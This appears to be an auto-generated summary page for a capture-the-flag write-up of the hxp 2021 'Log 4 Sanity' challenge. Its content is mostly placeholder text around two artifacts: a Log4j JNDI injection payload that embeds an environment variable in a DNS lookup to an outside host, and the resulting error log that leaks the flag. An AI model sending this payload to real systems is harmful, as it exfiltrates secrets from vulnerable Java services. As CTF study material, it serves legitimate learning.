# Log 4 Sanity

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E17325186A633810`
> Repository: p4-team/ctf
> Original path: 2021-12-19-hxp/log-4-sanity/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2021-12-19-hxp/log-4-sanity/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** 2021 12 19 Hxp
**Difficulty:** 

## Description

Public 2021 12 19 hxp write-up for Log 4 Sanity.

## Concept

Public 2021 12 19 hxp write-up for Log 4 Sanity.

## Objective

Reproduce the documented solution for Log 4 Sanity and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
${jndi:dns:kot.pl/${env:FLAG}}

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
2021-12-19 16:52:52,357 main WARN Error looking up JNDI resource [dns:kot.pl/<REDACTED_FLAG>]. javax.naming.InvalidNameException: Label exceeds 63 octets: pl/<REDACTED_FLAG>; remaining name '"kot.pl/<REDACTED_FLAG>"'

## Source

- Repository: `p4-team/ctf`
- Path: `2021-12-19-hxp/log-4-sanity/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2021-12-19-hxp/log-4-sanity/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
